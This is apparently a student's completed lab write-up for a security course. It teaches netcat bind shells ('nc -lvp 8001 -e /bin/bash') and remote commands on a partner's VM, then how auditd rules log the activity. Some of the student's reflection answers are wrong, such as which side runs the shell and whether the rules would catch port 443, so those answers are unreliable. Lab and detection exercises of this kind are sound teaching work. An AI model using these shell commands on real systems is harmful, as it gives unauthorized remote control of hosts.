# Objective:
In this activity, you will understand how APTs set up backdoors to maintain access (persistence) to compromised systems. It is important to understand how attackers are able to obtain a shell on a remote system since it is a common method of maintaining access and stealing data (exfiltration or exfil). netcat is a simple but powerful program for establishing connections. netcat derives its name from the linux command for typing the contents of files: cat (short for concatenate – join).

# Scenario:
Two systems can directly communicate to each other on an arbitrary port (i.e. there's no firewall or other device preventing them from communicating directly to each other.) Bob is the victim and Eve is the attacker, so one of you will be Bob for the duration of the assignment and the other one Eve. When the first person is done, switch roles.

# Instructions:
## Part 1: Preparation
1. Log in to your Kali Linux VM
2. If you haven’t already done so, change your Kali hostname to kali01-<your first name>
3. **Important:** Check if your VM can sudo apt update. If you get  a signature verification error like the screenshot below. Run this command:

<img width="624" height="123" alt="{5531F009-3872-4C02-B005-CC85893F3D20}" src="https://github.com/user-attachments/assets/2bc1b46f-7a3e-41cc-9bdf-2547d6740456" />

<img width="459" height="75" alt="{63D22749-A2CF-4182-9318-B93DA4950FA9}" src="https://github.com/user-attachments/assets/86afef23-6ce1-4c72-8cea-5562b093ca17" />

* If you’re curious why check out this link: [https://www.kali.org/blog/new-kali-archive-signing-key/](http://www.kali.org/blog/new-kali-archive-signing-key/)
4. `sudo apt update && sudo apt upgrade -y`

## Part 2: Installing Auditd
Auditd is a user-space component of the Linux Auditing System. It collects and writes audit log file records to the disk. These records can then be viewed using ausearch or aureport.
1. Install auditd: sudo apt install auditd audispd-plugins      
2. Enable and start auditd. Check that it’s running:
* sudo systemctl enable auditd      
* sudo systemctl start auditd     
* sudo systemctl status auditd

<img width="621" height="101" alt="{FEB84368-08AE-4C64-9B4E-743E98703921}" src="https://github.com/user-attachments/assets/a25efec7-dd95-4cb2-9eaf-0deb96d57791" />

3. Log out and then log back in
4. Check that logs are being written using ausearch: `sudo ausearch -m USER_LOGIN -ts recent`. You should be able to see the logs from you just logged in.
* `-m`: Lets you search for an event matching a given message type. I.e `USER_LOGIN`
* `-ts`: Specifies how far back you want to search for logs. You can use a specific timestamp or words such as today, boot, yesterday, recent, etc. In this case we use recent, which pulls events from the last 10 minutes.

**Example**

<img width="605" height="43" alt="{2AAD4737-0244-4811-A1CE-6CB1C74E657D}" src="https://github.com/user-attachments/assets/8fea78dd-9a83-4bba-85d7-28d9982b47f0" />

### Rule #1: We’re going to add an audit rule that logs all executions of /bin/bash
* Run which bash  (should output /usr/bin/bash or something similar)
* Auditctl rules from the command line get erased if you restart your system, so to maintain persistent rules, we are going to create a rules file.  
`sudo nano /etc/audit/rules.d/netcat-lab.rules`  
* To your file add: `-a always,exit -F arch=b64 -S execve -F path=<path from which bash> -k bash-from-nc`    
> `-a always,exit` specifies that the system should always log this event when the syscall exits.
> `-F arch=b64` matches 64-bit syscalls. 
> `-S bind/connect` are the network syscalls we are going to be matching.
> `-k` specifies the keys that we are going to use to search for these rules later.

### Rules #2 and #3: To the same file, we’re going to add two rules that logs system calls to bind and connect. 
* Bind Rule: `sudo auditctl -a always,exit -F arch=b64 -S bind -k socket-bind`
* Connect Rule: `sudo auditctl -a always,exit -F arch=b64 -S connect -k socket-connect`
* Save file and restart auditd: `sudo systemctl restart auditd`

**Deliverable 1** Screenshot of your rules file
## Part 3: Let’s IM on the DL
**Bob:** Take note of your IP.
**Bob:** In your terminal type the command `nc -lvp 8001`
On Bob’s computer, a listener `-l` (lower case L) is started on port 8001 and anyone that connects to it will get a command prompt on Bob's computer. The `-v` is for verbose mode. It is always a good option, so you know what is going on as the shell is being set up.
**Eve:** In your terminal type the command `nc X.X.X.X 8001`. Replace `X.X.X.X` with Bob’s IP. 
Eve is now connected to Bob’s computer.
On Bob’s computer you should see a message about a connection.
**Eve:** Type `Rut roh… I’m <Your First Name> in SEC250 and now I'm on your host!`
**Bob:** You should see the message from Eve.

**Deliverable 2:** Screenshot of both Bob and Eve’s screen.
* Label each screenshot with the students name and whether or not you were Bob or Eve. I.e John as Eve
Matt's view (as Eve)
<img width="408" height="77" alt="{55E22A26-81FE-41BB-B5B1-6C611A64FFF8}" src="https://github.com/user-attachments/assets/0230bbc8-22fd-49b2-85a0-df29d38e0290" />

Eleanor's View (as bob)
<img width="399" height="99" alt="{CEDFFF18-D1B5-494D-A45E-E1E519B429DE}" src="https://github.com/user-attachments/assets/3f4434c0-766b-4a57-bb71-78acf5db90a0" />





## Part 4: But your computer is my computer…
**Bob:** Break the previous ncat session (control + c)
**Bob:** nc -lvp 8001 -e /bin/bash 
Once the connection is established, the -e /bin/bash argument takes effect. The system runs the /bin/bash shell and redirects its input and output over the network connection.
**Eve:** nc X.X.X.X 8001  and replace X.X.X.X with Bob’s IP.
Eve should not see much, but is now logged into Bob's system and can type commands as if she was sitting in front of his host.
**Eve:** Run the command hostname. You should see the computer name of Bob's host.
**Deliverable 3:** Bob and Eve take a screenshot of inputs and outputs
**Eve:** Run the  ifconfig  which should display the IP address of Bob's system.
**Deliverable 4:** Bob and Eve take a screenshot of inputs and outputs
Matt's View (as Eve)

<img width="599" height="361" alt="{1F33C285-A88F-4CDE-B25E-B1D6BEF40A4B}" src="https://github.com/user-attachments/assets/8ee7eb28-1904-4bae-92a4-b64ed78aca4f" />


**Eve:** touch FakeEvidenceHere.txt   
echo “password is 1337”>FakeEvidenceHere.txt     
**Bob:** Open new terminal & enter the command: cat FakeEvidenceHere.txt    
**Deliverable 5:** Bob and Eve take a screenshot of inputs and outputs

Matt's view (as eve)
<img width="398" height="48" alt="{B4994823-E4F7-4905-8E24-06142B27150E}" src="https://github.com/user-attachments/assets/d766751a-77b2-48e4-8f80-635eed2e681f" />

Eleanor's view (as bob)
<img width="264" height="52" alt="{5E07E1B7-F698-447B-81EC-ECCE72685A57}" src="https://github.com/user-attachments/assets/61d2a826-2772-4462-a266-0efe68d0c048" />

## Part 5: Switch!
1. Repeat all of Part 3 and Part 4 with roles switched. 
* **Deliverable 6-9:** Same snips as deliverables 2-5 this time as the opposite role.

matt's View (as bob) 
<img width="477" height="122" alt="{1028C50C-3B06-4041-88E1-E1A6DAF1941B}" src="https://github.com/user-attachments/assets/8fd1f3fd-8e56-415e-90e6-ba4a3266e6a9" />

matt's view (as bob)
<img width="280" height="62" alt="{45C14F44-3E68-4A64-B073-8ECFC664BAF4}" src="https://github.com/user-attachments/assets/83d2fd96-b4e9-4856-8f95-4cd7f41fae80" />

## Part 6: Logs
To see the results of the rules we created we need to use ausearch.
1. To see the results of the /usr/bin/bash rule: `sudo ausearch -k bash-from-nc -i | grep 8001`
> `-k` lets us filter events by their key and `-i` puts the port information into human readable values.
2. To see the results of the Bind rule: `sudo ausearch -k socket-bind | grep 800`1    
3. To see the results of the Connect rule: `sudo ausearch -k socket-connect -i | grep 8001` 
**Deliverable 10:** A screenshot of all three ausearch outputs like the screenshot below (exception for 3rd log has been made)

<img width="757" height="99" alt="{144636B3-19CD-4617-9E52-3FE11FB1B97C}" src="https://github.com/user-attachments/assets/bf6c3115-61a7-4201-8bcf-0f382848e0f2" />

<img width="770" height="544" alt="{1475E11B-D75C-4CAB-9855-C9BBCCB55ABC}" src="https://github.com/user-attachments/assets/a95b47d8-a269-4fa7-a02b-3ee1d4b742fa" />

## Part 7: Reflection
**Deliverable 11:** Answer the following questions based on your experience in this lab:
* Explain, in your own words, how the `nc -lvp 8001` listener and `nc X.X.X.X 8001` client produced an interactive shell. Which side is executing the shell process in each variant?
> when running the -lvp command, the listener is essentially opening up for anyone to connect into their open port. this allows the client to establish a connection and communicate through the shell with the listener making them (the client) the side that is executing the shell process in each variant
* What is the difference in behavior between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does the -e option change the attacker's capabilities?
> when adding the -e argument, it essentially redirects its input and output over the network connection which then allows the client to run commands on the listener's shell
* Why does sending plain text (e.g., echo “password is 1337” > FakeEvidenceHere.txt) demonstrate persistence of command execution, and where is that file stored? 
> it demonstrates persistence of command execution since a change the client made remotely into the listener's computer shows that they can access any local file on their computer and modify it in some way without the need for any sort of authentication
* How might an attacker escalate from this simple shell to long-term control? List at least three techniques (e.g., persistence mechanisms, privilege escalation, scheduling tasks).
> the attacker could implement a script that keeps the connection open or runs the -e argument once in a while to 'refresh' the connection.
> they could also modify access permissions within the listener's machine granting the attacker more elevated privilleges.
> lastly, the attacker can also schedule different tasks to run such as a scan of the listener's computer for any new files or data that could be of interest to the attacker 
* Examine the ausearch output from your bash-from-nc rule. What specific information does the audit log capture about the bash execution? Identify at least 4 key fields (e.g., timestamp, user, process ID, parent process) and explain why each would be valuable to a security analyst.
> keeps track of the time stamp, message, process title, and type.
> these fields can be of interest to a security analyst to see how many attempts were made for running specific commands and see if there is any suspicious activity (like running the same command 30 times in 2 minutes) and if the command is trying to access or run something potentially malicious
* Your audit rule captured the bash execution on port 8001. If an attacker used port 443 instead (HTTPS), would your current rules still detect the activity? Why or why not? How might you modify your audit rules to be more flexible?
> no. our rules dont specify a port so generally, it would detect something on a different port aside from 8001 but since 443 is an HTTPS port, there are different measures/structure in pace so our rules would not catch that. we would need to tweak our rules to look for HTTPS activity




